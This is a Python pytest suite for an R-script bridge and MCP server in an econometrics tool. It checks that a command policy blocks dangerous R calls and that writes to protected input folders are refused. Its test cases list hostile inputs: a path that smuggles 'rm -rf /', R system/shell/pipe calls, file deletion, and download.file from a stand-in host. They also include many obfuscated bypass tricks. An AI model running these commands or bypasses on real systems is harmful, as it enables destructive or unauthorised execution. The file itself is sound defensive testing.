"""Kausal 内置 R (Rscript) MCP 桥接层与零依赖 Stdio MCP 服务全链路单测。"""

from __future__ import annotations

import base64
import json
import os
from pathlib import Path
import stat
import subprocess
import sys

import pytest

from killstata_econometrics_engine import r_bridge as rb
from killstata_econometrics_engine.r_bridge import (
    ENV_CUSTOM_R_PATH,
    ENV_WORKSPACE_INPUTS,
    ENV_WORKSPACE_OUTPUTS,
    RBridge,
    probe_r_installation,
    scan_r_command_policy,
    scan_r_readonly_violations,
)
from killstata_econometrics_engine.r_mcp_server import TOOLS, RMcpServer

ENGINE_SRC = str(Path(__file__).resolve().parents[1] / "src")

# 1x1 合法 PNG 最小字节序列
TINY_PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+X2ZkAAAAASUVORK5CYII="
)


def _make_fake_rscript(directory: Path, name: str = "Rscript") -> Path:
    """创建一个真实可执行的 Python stub 充当 Rscript，用于无 R 环境全链路验证。"""
    exe = directory / name
    stub = f"""#!{sys.executable}
import base64, json, os, sys, time
from pathlib import Path

args = sys.argv[1:]
if "--version" in args:
    sys.stderr.write("Rscript (R) version 4.4.2 (2024-10-31)\\n")
    raise SystemExit(0)

# 验证必须携带 --vanilla
if "--vanilla" not in args:
    sys.stderr.write("ERROR: missing --vanilla flag\\n")
    raise SystemExit(2)

# 处理 -e 只读查询（r_packages / r_inspect_data .rds/.RData）
if "-e" in args:
    idx = args.index("-e")
    expr = args[idx + 1] if idx + 1 < len(args) else ""
    if "installed.packages()" in expr:
        sys.stdout.write("fixest\\t0.12.1\\n")
        sys.stdout.write("rdrobust\\t2.2\\n")
        sys.stdout.write("ggplot2\\t3.5.1\\n")
        sys.stdout.write("base\\t4.4.2\\n")
        raise SystemExit(0)
    if "readRDS(" in expr:
        sys.stdout.write("DATAFRAME\\t120\\t3\\n")
        sys.stdout.write("VAR\\tid\\tinteger\\n")
        sys.stdout.write("VAR\\ty\\tnumeric\\n")
        sys.stdout.write("VAR\\ttreated\\tlogical\\n")
        raise SystemExit(0)
    if "load(" in expr:
        sys.stdout.write("OBJ\\tpanel_df\\tdata.frame\\t250\\t5\\n")
        sys.stdout.write("OBJ\\tmeta_note\\tcharacter\\t1\\t0\\n")
        raise SystemExit(0)
    sys.stdout.write("ok\\n")
    raise SystemExit(0)

# 处理 wrapper.R 执行
user_script = os.environ.get("KAUSAL_R_USER_SCRIPT", "")
graphs_dir = os.environ.get("KAUSAL_R_GRAPHS_DIR", "")
summary_out = os.environ.get("KAUSAL_R_SUMMARY_OUT", "")
code_text = Path(user_script).read_text(encoding="utf-8") if user_script and Path(user_script).is_file() else ""

if "TRIGGER_TIMEOUT" in code_text:
    time.sleep(5)
    raise SystemExit(0)

if "TRIGGER_ERROR" in code_text:
    sys.stderr.write("Error in eval: object 'missing_var' not found\\n")
    raise SystemExit(1)

if "BIG_LOG" in code_text:
    for i in range(1, 121):
        sys.stdout.write(f"r output line {{i}}: beta={{i * 0.01:.2f}}\\n")
else:
    sys.stdout.write("Executed R script successfully\\n")

if "MAKE_PLOT" in code_text and graphs_dir:
    gdir = Path(graphs_dir)
    gdir.mkdir(parents=True, exist_ok=True)
    png_bytes = base64.b64decode("{base64.b64encode(TINY_PNG).decode('ascii')}")
    (gdir / "plot_01.png").write_bytes(png_bytes)

if "FIT_MODEL" in code_text and summary_out:
    summary_payload = {{
        "models": [
            {{
                "name": "m1",
                "class": "fixest",
                "n_obs": 1000,
                "r_squared": 0.412,
                "adj_r_squared": 0.408,
                "coefficients": [
                    {{"term": "treated", "estimate": 1.25, "std_error": 0.31, "statistic": 4.03, "p_value": 0.0001}},
                    {{"term": "x1", "estimate": -0.42, "std_error": 0.12, "statistic": -3.5, "p_value": 0.0005}},
                ],
            }}
        ]
    }}
    Path(summary_out).write_text(json.dumps(summary_payload), encoding="utf-8")

raise SystemExit(0)
"""
    exe.write_text(stub, encoding="utf-8")
    exe.chmod(exe.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
    return exe


# ─────────────────────────────────────────────────────────────────────────────
# 1. --probe 只读路径探测测试
# ─────────────────────────────────────────────────────────────────────────────


def test_probe_no_r_available(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_CUSTOM_R_PATH, raising=False)
    res = probe_r_installation(
        None,
        platform_system="Darwin",
        search_candidates=[tmp_path / "missing_Rscript"],
        check_path_cli=False,
    )
    assert res["available"] is False
    assert isinstance(res["checkedAt"], int) and res["checkedAt"] > 0
    assert res.get("reason")


def test_probe_fake_rscript_executable_and_directory(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_CUSTOM_R_PATH, raising=False)
    r_home = tmp_path / "R-4.4.2"
    bin_dir = r_home / "bin"
    bin_dir.mkdir(parents=True)
    fake_exe = _make_fake_rscript(bin_dir, "Rscript")

    # 1) 直接传入可执行文件路径
    res_exe = probe_r_installation(str(fake_exe), platform_system="Darwin")
    assert res_exe["available"] is True
    assert res_exe["rscriptPath"] == str(fake_exe)
    assert res_exe["version"] == "4.4.2"
    assert isinstance(res_exe["checkedAt"], int)

    # 2) 传入安装根目录（自动查找 bin/Rscript）
    res_dir = probe_r_installation(str(r_home), platform_system="Darwin")
    assert res_dir["available"] is True
    assert res_dir["rscriptPath"] == str(fake_exe)
    assert res_dir["version"] == "4.4.2"

    # 3) 模拟 Windows 目录结构 (bin/x64/Rscript.exe)
    win_home = tmp_path / "WinR"
    win_x64 = win_home / "bin" / "x64"
    win_x64.mkdir(parents=True)
    win_exe = _make_fake_rscript(win_x64, "Rscript.exe")
    res_win = probe_r_installation(str(win_home), platform_system="Windows")
    assert res_win["available"] is True
    assert res_win["rscriptPath"] == str(win_exe)
    assert res_win["version"] == "4.4.2"


@pytest.mark.parametrize("bad_path", ["/usr/bin/Rscript\nrm -rf /", "C:\\R\\Rscript.exe\r\n", "/usr/bin/Rscript\x00"])
def test_probe_rejects_illegal_control_chars(bad_path: str) -> None:
    res = probe_r_installation(bad_path, platform_system="Darwin")
    assert res["available"] is False
    assert "control" in str(res.get("reason", "")).lower() or "nul" in str(res.get("reason", "")).lower()


def test_probe_cli_emits_single_line_json(tmp_path: Path) -> None:
    fake_exe = _make_fake_rscript(tmp_path, "Rscript")
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env.pop(ENV_CUSTOM_R_PATH, None)
    proc = subprocess.run(
        [sys.executable, "-m", "killstata_econometrics_engine.r_bridge", "--probe", "--r-path", str(fake_exe)],
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0
    lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(lines) == 1
    payload = json.loads(lines[0])
    assert payload["available"] is True
    assert payload["rscriptPath"] == str(fake_exe)
    assert payload["version"] == "4.4.2"
    assert isinstance(payload["checkedAt"], int)


# ─────────────────────────────────────────────────────────────────────────────
# 2. 4 道安全护栏测试（命令拦截 + 原始数据只读保护 + symlink / /var / Windows + 路径边界）
# ─────────────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "dangerous_code",
    [
        'system("ls -la")',
        'base::system2("id")',
        'shell("dir")',
        'con <- pipe("whoami")',
        'unlink("foo.csv")',
        'file.remove("a.rds")',
        'file.rename("a.csv", "b.csv")',
        'install.packages("fixest")',
        'utils::update.packages(ask = FALSE)',
        'remotes::install_github("lrberge/fixest")',
        'devtools::install_cran("did")',
        'pak::pkg_install("fixest")',
        'BiocManager::install("limma")',
        'download.file("https://evil.test/x.R", "x.R")',
        'eval(parse(text = "system(\'id\')"))',
        'evalq(parse(text = "1+1"))',
        'do.call("system", list("id"))',
        'do.call(system2, list("whoami"))',
        'do.call("install.packages", list("foo"))',
        'do.call(base::unlink, list("a.csv"))',
        'do.call(args = list("id"), what = "system")',
        'get("system")("id")',
        'get(envir = baseenv(), x = "system")("id")',
        'match.fun(FUN = "unlink")("a.csv")',
        '`system`("id")',
        'processx::`run`("id")',
        'fs::\nfile_delete("../inputs/raw.csv")',
        'pak::\n`pkg_install`("fixest")',
    ],
)
def test_r_command_policy_blocks_dangerous_calls(dangerous_code: str, tmp_path: Path) -> None:
    hits = scan_r_command_policy(dangerous_code)
    assert len(hits) >= 1, f"expected blocked: {dangerous_code}"
    assert hits[0].rule == "command-policy"

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        custom_r_path=str(fake_exe),
    )
    res = bridge.r_run(code=dangerous_code)
    assert res["ok"] is False
    assert res["rc"] == rb.POLICY_RC
    assert res["error"]["kind"] == "policy_blocked"


def test_r_command_policy_ignores_comments_and_strings() -> None:
    safe_code = """
    # system("ls") inside comment is safe
    msg <- "do not call install.packages('x') or eval(parse(text='1'))"
    x <- lm(y ~ treat, data = df)
    """
    assert scan_r_command_policy(safe_code) == []


def test_readonly_input_protection_all_writers_and_setwd(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    source = tmp_path / "source"
    inputs.mkdir()
    outputs.mkdir()
    source.mkdir()

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        workspace_source_dir=source,
        custom_r_path=str(fake_exe),
    )

    blocked_cases = [
        f'write.csv(df, "{inputs}/panel.csv")',
        'write.csv2(df, file = "../inputs/panel.csv")',
        f'write.table(df, "{inputs}/t.txt")',
        'writeLines("hi", "../inputs/note.txt")',
        f'saveRDS(df, "{inputs}/model.rds")',
        f'save(df, file = "{source}/workspace.RData")',
        f'haven::write_dta(df, "{inputs}/out.dta")',
        f'haven::write_sav(df, "{inputs}/out.sav")',
        f'readr::write_csv(df, "{inputs}/out.csv")',
        f'data.table::fwrite(df, "{inputs}/fast.csv")',
        f'ggplot2::ggsave("{inputs}/fig.png")',
        f'png("{inputs}/fig.png")',
        f'pdf("{source}/fig.pdf")',
        f'jpeg("{inputs}/fig.jpg")',
        f'svg("{inputs}/fig.svg")',
        f'sink("{inputs}/out.log")',
        f'cat("hello", file = "{inputs}/out.txt")',
        f'file.copy("a.csv", "{inputs}/a.csv")',
        'file.copy(from = "a.csv", "../inputs/b.csv")',
        # 具名首参 + 位置路径参数混写绕过回归
        'write.csv(x = df, "../inputs/raw.csv")',
        'saveRDS(object = m, "../inputs/m.rds")',
        'data.table::fwrite(x = dt, "../inputs/a.csv")',
        # 跨行与 file.path 拼接
        'write.csv(\n  df,\n  file = file.path("..", "inputs", "nested.csv")\n)',
        # setwd 切入 inputs 本身与后续相对写入
        'setwd("../inputs")\nwrite.csv(df, "raw.csv")',
        f'setwd("{source}")',
    ]

    for code in blocked_cases:
        res = bridge.r_run(code=code)
        assert res["ok"] is False, f"expected readonly block for: {code}"
        assert res["rc"] == rb.POLICY_RC
        assert res["error"]["kind"] == "policy_blocked"

    # 允许读取 inputs 并写入 outputs/r/
    allowed_cases = [
        f'df <- read.csv("{inputs}/panel.csv")\nwrite.csv(df, "{outputs}/r/clean.csv")',
        'ggsave("r/fig1.png")',
        'file.copy("../inputs/raw.csv", "r/copy.csv")',
        'cat("only stdout message\\n")',
    ]
    for code in allowed_cases:
        res = bridge.r_run(code=code)
        assert res["ok"] is True, f"unexpected block for: {code} -> {res.get('error')}"


def test_readonly_blocks_symlink_parent_macos_var_and_windows_paths(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    # 1) 父目录 symlink 逃逸写入尚未存在的新文件
    link_in = outputs / "link_in"
    link_in.symlink_to(inputs)

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        custom_r_path=str(fake_exe),
    )
    res_sym = bridge.r_run(code='write.csv(df, "link_in/new_evil.csv")')
    assert res_sym["ok"] is False
    assert res_sym["error"]["kind"] == "policy_blocked"

    # 2) macOS /private/var <-> /var 路径别名写入尚未存在的新文件
    inputs_str = str(inputs.resolve())
    if inputs_str.startswith("/private/var/"):
        var_alias = inputs_str.replace("/private/var/", "/var/", 1)
        res_var = bridge.r_run(code=f'saveRDS(df, "{var_alias}/new_evil.rds")')
        assert res_var["ok"] is False
        assert res_var["error"]["kind"] == "policy_blocked"

    # 3) Windows 路径（含空格与反斜杠）
    win_inputs = r"C:\Users\Alice\My Research\inputs"
    win_outputs = r"C:\Users\Alice\My Research\outputs"
    hits_abs = scan_r_readonly_violations(
        r'write.csv(df, "C:\\Users\\Alice\\My Research\\inputs\\raw data.csv")',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert len(hits_abs) == 1
    assert hits_abs[0].command == "write.csv"

    hits_rel = scan_r_readonly_violations(
        r'saveRDS(df, "..\\inputs\\raw data.rds")',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert len(hits_rel) == 1

    hits_ok = scan_r_readonly_violations(
        r'write.csv(df, "C:\\Users\\Alice\\My Research\\outputs\\r\\clean.csv")',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert hits_ok == []


def test_r_file_containment_and_nested_source_guard(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    outside = tmp_path / "outside"
    inputs.mkdir()
    outputs.mkdir()
    outside.mkdir()

    outside_r = outside / "escape.R"
    outside_r.write_text("x <- 1\n", encoding="utf-8")

    ok_r = outputs / "analysis.R"
    ok_r.write_text("x <- 1 + 1\n", encoding="utf-8")

    bad_r = outputs / "bad_write.R"
    bad_r.write_text(f'write.csv(df, "{inputs}/overwrite.csv")\n', encoding="utf-8")

    nested_bad = outputs / "helper.R"
    nested_bad.write_text('system("id")\n', encoding="utf-8")
    caller_r = outputs / "caller.R"
    caller_r.write_text(f'source("{nested_bad}")\n', encoding="utf-8")

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        custom_r_path=str(fake_exe),
    )

    # 越界 .R 被阻断
    assert bridge.r_run(r_file=str(outside_r))["error"]["kind"] == "policy_blocked"
    # 含双引号路径被拒
    assert bridge.r_run(r_file='bad"name.R')["error"]["kind"] == "invalid_request"
    # working_dir 设在 inputs 被拒
    assert bridge.r_run(code="x <- 1", working_dir=str(inputs))["error"]["kind"] == "policy_blocked"
    # 合法工作区内 .R 正常执行
    assert bridge.r_run(r_file=str(ok_r))["ok"] is True
    # 内部尝试覆写 inputs 的 .R 被拦截
    assert bridge.r_run(r_file=str(bad_r))["error"]["kind"] == "policy_blocked"
    # 嵌套 source() 含 system() 被拦截
    assert bridge.r_run(r_file=str(caller_r))["error"]["kind"] == "policy_blocked"
    # source() 工作区外文件被拦截
    assert bridge.r_run(code=f'source("{outside_r}")')["error"]["kind"] == "policy_blocked"


# ─────────────────────────────────────────────────────────────────────────────
# 3. 全部 6 工具完整链路测试（Fake Rscript + 图表落盘 + 模型摘要 + 分页缓存）
# ─────────────────────────────────────────────────────────────────────────────


def test_all_six_tools_end_to_end(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    # 准备 .csv、.dta、.rds、.RData 测试文件
    csv_path = inputs / "panel.csv"
    csv_path.write_text("id,y,group\n1,10.5,a\n2,20.0,b\n3,30.25,a\n", encoding="utf-8")

    import pandas as pd

    dta_path = inputs / "sample.dta"
    pd.DataFrame({"id": [1, 2], "y": [1.5, 2.5]}).to_stata(
        dta_path,
        write_index=False,
        version=118,
        data_label="R Bridge Test",
        variable_labels={"id": "Unit ID", "y": "Outcome"},
    )

    rds_path = inputs / "data.rds"
    rds_path.write_bytes(b"FAKE_RDS")
    rdata_path = inputs / "workspace.RData"
    rdata_path.write_bytes(b"FAKE_RDATA")

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        custom_r_path=str(fake_exe),
    )

    # 1) r_info
    info = bridge.r_info()
    assert info["available"] is True
    assert info["version"] == "4.4.2"
    assert info["policy"] == "enforce"
    assert info["workspace"]["inputsConfigured"] is True

    # 2) r_inspect_data (.csv, .dta, .rds, .RData + 越界拒绝)
    insp_csv = bridge.r_inspect_data(str(csv_path))
    assert insp_csv["ok"] is True
    assert insp_csv["format"] == "csv"
    assert insp_csv["n_obs"] == 3
    assert insp_csv["n_vars"] == 3
    assert [v["type"] for v in insp_csv["variables"]] == ["numeric", "numeric", "character"]

    insp_dta = bridge.r_inspect_data(str(dta_path))
    assert insp_dta["ok"] is True
    assert insp_dta["format"] == "dta"
    assert insp_dta["n_obs"] == 2
    assert insp_dta["data_label"] == "R Bridge Test"

    insp_rds = bridge.r_inspect_data(str(rds_path))
    assert insp_rds["ok"] is True
    assert insp_rds["format"] == "rds"
    assert insp_rds["n_obs"] == 120
    assert [v["name"] for v in insp_rds["variables"]] == ["id", "y", "treated"]

    insp_rdata = bridge.r_inspect_data(str(rdata_path))
    assert insp_rdata["ok"] is True
    assert insp_rdata["n_objects"] == 2
    assert insp_rdata["objects"][0]["name"] == "panel_df"

    outside_csv = tmp_path / "secret.csv"
    outside_csv.write_text("a\n1\n", encoding="utf-8")
    assert bridge.r_inspect_data(str(outside_csv))["ok"] is False

    # 3) r_lint_script（带真实行号）
    lint_bad = bridge.r_lint_script(
        code='x <- c(1, 2\nsystem("ls")\nwrite.csv(df, "../inputs/x.csv")'
    )
    assert lint_bad["ok"] is True
    assert lint_bad["clean"] is False
    by_rule = {f["rule"]: f for f in lint_bad["findings"]}
    assert by_rule["unbalanced-delimiters"]["line"] == 1
    assert by_rule["command-policy"]["line"] == 2
    assert by_rule["readonly-input-protection"]["line"] == 3

    # 4) r_packages
    pkgs = bridge.r_packages()
    assert pkgs["ok"] is True
    assert pkgs["rVersion"] == "4.4.2"
    assert pkgs["totalInstalled"] == 4
    key_names = {p["name"] for p in pkgs["keyPackages"]}
    assert {"fixest", "rdrobust", "ggplot2"}.issubset(key_names)

    pkgs_filtered = bridge.r_packages(packages=["fixest", "nonexistent_pkg"])
    assert pkgs_filtered["ok"] is True
    assert pkgs_filtered["packages"] == [
        {"name": "fixest", "installed": True, "version": "0.12.1"},
        {"name": "nonexistent_pkg", "installed": False, "version": None},
    ]

    # 5) r_run（图表落盘 + 回归摘要提取 + 大日志截断与引用缓存）
    run_res = bridge.r_run(code="# BIG_LOG MAKE_PLOT FIT_MODEL\nx <- 1")
    assert run_res["ok"] is True
    assert run_res["rc"] == 0
    assert run_res["r"]["version"] == "4.4.2"
    assert run_res["log"]["truncated"] is True
    assert run_res["log"]["lines_total"] >= 120
    log_ref = run_res["log"]["ref"]
    assert log_ref == f"log://{run_res['run_id']}"

    assert len(run_res["models"]) == 1
    assert run_res["models"][0]["class"] == "fixest"
    assert run_res["models"][0]["n_obs"] == 1000
    assert run_res["models"][0]["coefficients"][0]["term"] == "treated"

    assert len(run_res["graphs"]) == 1
    graph_rel = run_res["graphs"][0]["path"]
    assert graph_rel.startswith(f"r/graphs/{run_res['run_id']}/")
    assert graph_rel.endswith(".png")
    assert (outputs / graph_rel).read_bytes() == TINY_PNG

    # 6) r_get_artifact 分页拉取日志与图表元信息
    page1 = bridge.r_get_artifact(log_ref, start_line=1, max_lines=10)
    assert page1["ok"] is True
    assert page1["lines_returned"] == 10
    assert page1["has_more"] is True
    assert "r output line 1:" in page1["text"]

    tail_page = bridge.r_get_artifact(log_ref, start_line=-5, max_lines=10)
    assert tail_page["ok"] is True
    assert tail_page["lines_returned"] == 5
    assert "r output line 120:" in tail_page["text"]

    graph_meta = bridge.r_get_artifact(run_res["graphs"][0]["ref"])
    assert graph_meta["ok"] is True
    assert graph_meta["path"] == graph_rel
    assert graph_meta["mimeType"] == "image/png"

    missing = bridge.r_get_artifact("log://does-not-exist")
    assert missing["ok"] is False
    assert missing["error"]["kind"] == "artifact_not_found"

    # 运行时错误与超时处理
    err_run = bridge.r_run(code="# TRIGGER_ERROR")
    assert err_run["ok"] is False
    assert err_run["rc"] == 1
    assert err_run["error"]["kind"] == "r_runtime_error"

    timeout_run = bridge.r_run(code="# TRIGGER_TIMEOUT", timeout_ms=1000)
    assert timeout_run["ok"] is False
    assert timeout_run["rc"] == rb.TIMEOUT_RC
    assert timeout_run["error"]["kind"] == "timeout"


def test_r_run_without_local_r_returns_structured_not_found(tmp_path: Path) -> None:
    bridge = RBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        probe_fn=lambda _p=None: {
            "available": False,
            "reason": "R not installed",
            "checkedAt": 1700000000000,
        },
    )
    res = bridge.r_run(code="1 + 1")
    assert res["ok"] is False
    assert res["rc"] == rb.R_NOT_FOUND_RC
    assert res["error"]["kind"] == "r_not_found"

    pkgs = bridge.r_packages()
    assert pkgs["ok"] is False
    assert pkgs["error"]["kind"] == "r_not_found"


# ─────────────────────────────────────────────────────────────────────────────
# 4. 真实子进程 Stdio NDJSON MCP 协议、stdout 零污染与 -32602 参数校验测试
# ─────────────────────────────────────────────────────────────────────────────


def test_mcp_server_subprocess_ndjson_protocol_and_stdout_isolation(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    fake_exe = _make_fake_rscript(tmp_path)

    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env[ENV_WORKSPACE_INPUTS] = str(inputs)
    env[ENV_WORKSPACE_OUTPUTS] = str(outputs)
    env[ENV_CUSTOM_R_PATH] = str(fake_exe)

    # 故意调用 print() 验证 fd 1 -> fd 2 重定向后 stdout 零污染
    wrapper = (
        "from killstata_econometrics_engine import r_mcp_server as srv\n"
        "proto_in, proto_out = srv._protect_stdio()\n"
        "print('NOISY_R_STDOUT_MUST_GO_TO_STDERR')\n"
        "server = srv.RMcpServer()\n"
        "raise SystemExit(server.serve_streams(proto_in, proto_out))\n"
    )

    requests = [
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-03-26",
                "capabilities": {},
                "clientInfo": {"name": "test", "version": "1.0"},
            },
        },
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": 2, "method": "ping"},
        {"jsonrpc": "2.0", "id": 3, "method": "tools/list"},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "r_info", "arguments": {}}},
        {
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {"name": "r_lint_script", "arguments": {"code": "m <- lm(y ~ x)"}},
        },
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "r_packages", "arguments": {}}},
        {
            "jsonrpc": "2.0",
            "id": 7,
            "method": "tools/call",
            "params": {"name": "r_run", "arguments": {"code": 'system("id")'}},
        },
        {
            "jsonrpc": "2.0",
            "id": 8,
            "method": "tools/call",
            "params": {"name": "r_run", "arguments": {"code": "# FIT_MODEL MAKE_PLOT\n1 + 1"}},
        },
    ]
    stdin_payload = "\n".join(json.dumps(r) for r in requests) + "\n"

    proc = subprocess.run(
        [sys.executable, "-c", wrapper],
        input=stdin_payload,
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert proc.returncode == 0
    assert "NOISY_R_STDOUT_MUST_GO_TO_STDERR" in proc.stderr
    assert "NOISY_R_STDOUT_MUST_GO_TO_STDERR" not in proc.stdout

    out_lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(out_lines) == 8
    responses = {json.loads(ln)["id"]: json.loads(ln) for ln in out_lines}

    # id=1 initialize
    assert responses[1]["result"]["serverInfo"]["name"] == "kausal-r"
    assert responses[1]["result"]["protocolVersion"] == "2025-03-26"

    # id=2 ping
    assert responses[2]["result"] == {}

    # id=3 tools/list 精确 6 工具与 annotations
    tool_list = responses[3]["result"]["tools"]
    assert len(tool_list) == 6
    by_name = {t["name"]: t for t in tool_list}
    assert set(by_name.keys()) == {
        "r_info",
        "r_inspect_data",
        "r_lint_script",
        "r_get_artifact",
        "r_packages",
        "r_run",
    }
    for ro_name in ("r_info", "r_inspect_data", "r_lint_script", "r_get_artifact", "r_packages"):
        assert by_name[ro_name]["annotations"]["readOnlyHint"] is True
        assert by_name[ro_name]["annotations"]["destructiveHint"] is False
        assert by_name[ro_name]["annotations"]["openWorldHint"] is False
    assert by_name["r_run"]["annotations"]["readOnlyHint"] is False

    # id=4 r_info
    assert responses[4]["result"]["structuredContent"]["available"] is True
    assert responses[4]["result"]["isError"] is False

    # id=5 r_lint_script
    assert responses[5]["result"]["structuredContent"]["clean"] is True

    # id=6 r_packages
    assert responses[6]["result"]["structuredContent"]["ok"] is True

    # id=7 r_run policy blocked
    assert responses[7]["result"]["structuredContent"]["error"]["kind"] == "policy_blocked"
    assert responses[7]["result"]["isError"] is True

    # id=8 r_run success with model + graph
    run_sc = responses[8]["result"]["structuredContent"]
    assert run_sc["ok"] is True
    assert len(run_sc["models"]) == 1
    assert len(run_sc["graphs"]) == 1
    assert responses[8]["result"]["isError"] is False


def test_mcp_server_direct_module_invocation(tmp_path: Path) -> None:
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env[ENV_WORKSPACE_INPUTS] = str(tmp_path)
    env[ENV_WORKSPACE_OUTPUTS] = str(tmp_path)
    stdin_payload = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "ping"}) + "\n"
    proc = subprocess.run(
        [sys.executable, "-m", "killstata_econometrics_engine.r_mcp_server"],
        input=stdin_payload,
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0
    lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(lines) == 1
    assert json.loads(lines[0]) == {"jsonrpc": "2.0", "id": 1, "result": {}}


def test_mcp_server_strict_32602_validation_and_zero_heavy_imports() -> None:
    server = RMcpServer()
    assert len(TOOLS) == 6

    # 未知方法 -> -32601
    assert server.handle_message({"jsonrpc": "2.0", "id": 1, "method": "unknown/method"})["error"]["code"] == -32601

    # 未知工具 -> -32602
    assert (
        server.handle_message(
            {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "no_such_tool"}}
        )["error"]["code"]
        == -32602
    )

    # 非法参数类型 / 缺失必填 / 越界 -> 全部 -32602
    bad_calls = [
        {"name": "r_inspect_data", "arguments": {}},
        {"name": "r_inspect_data", "arguments": {"path": 123}},
        {"name": "r_inspect_data", "arguments": {"path": "a.csv", "max_vars": True}},
        {"name": "r_inspect_data", "arguments": {"path": "a.csv", "max_vars": 0}},
        {"name": "r_inspect_data", "arguments": {"path": "a.csv", "include_value_labels": "yes"}},
        {"name": "r_get_artifact", "arguments": {"ref": ""}},
        {"name": "r_get_artifact", "arguments": {"ref": "log://1", "max_lines": 5000}},
        {"name": "r_packages", "arguments": {"packages": "fixest"}},
        {"name": "r_packages", "arguments": {"packages": [123]}},
        {"name": "r_run", "arguments": {"code": 123}},
        {"name": "r_run", "arguments": {"code": "1+1", "timeout_ms": False}},
        {"name": "r_run", "arguments": {"code": "1+1", "timeout_ms": 500}},
        {"name": "r_run", "arguments": {"code": "1+1", "include_full_log": 1}},
    ]
    for idx, call_params in enumerate(bad_calls, start=10):
        resp = server.handle_message(
            {"jsonrpc": "2.0", "id": idx, "method": "tools/call", "params": call_params}
        )
        assert resp is not None
        assert resp["error"]["code"] == -32602, f"expected -32602 for {call_params}, got {resp}"

    # 零重依赖顶层导入验证
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    proc = subprocess.run(
        [
            sys.executable,
            "-c",
            (
                "import sys, killstata_econometrics_engine.r_bridge, "
                "killstata_econometrics_engine.r_mcp_server; "
                "assert 'numpy' not in sys.modules and 'pandas' not in sys.modules"
            ),
        ],
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr


# ─────────────────────────────────────────────────────────────────────────────
# 5. Wave 1B 安全加固回归测试（raw string、引号函数调用、|> 管道、do.call 前缀匹配、writeLines 误杀修复）
# ─────────────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "bypass_code",
    [
        'x <- r"(hello " world)"; system("id")',
        'x <- R"---(tricky " quote ) inside)---"\nsystem("id")',
        '"system"("id")',
        "'system'('id')",
        'base::"system"("id")',
        "processx::'run'('id')",
        '"system" |> do.call(list("id"))',
        '"system" |> get()("id")',
        '"id" |> get("system")()',
        '"system" |> match.fun()("id")',
        'do.call(args = list("id"), w = "system")',
        'do.call(args = list("id"), wh = "system")',
        'do.call(args = list("id"), wha = "system")',
        '"processx"::run("id")',
        '`processx`::run("id")',
        '"pak"::pkg_install("x")',
        '"devtools"::install_github("x/y")',
        'base::r"(system)"("id")',
        'r"(processx)"::r"(run)"("id")',
        'do.call(base::"system", list("id"))',
        'do.call(processx::"run", list("id"))',
        'do.call("base"::r"(system)", list("id"))',
    ],
)
def test_r_wave1b_command_policy_bypasses_blocked(bypass_code: str, tmp_path: Path) -> None:
    hits = scan_r_command_policy(bypass_code)
    assert len(hits) >= 1, f"expected blocked: {bypass_code}"
    assert hits[0].rule == "command-policy"

    fake_exe = _make_fake_rscript(tmp_path)
    bridge = RBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        custom_r_path=str(fake_exe),
    )
    res = bridge.r_run(code=bypass_code)
    assert res["ok"] is False
    assert res["rc"] == rb.POLICY_RC
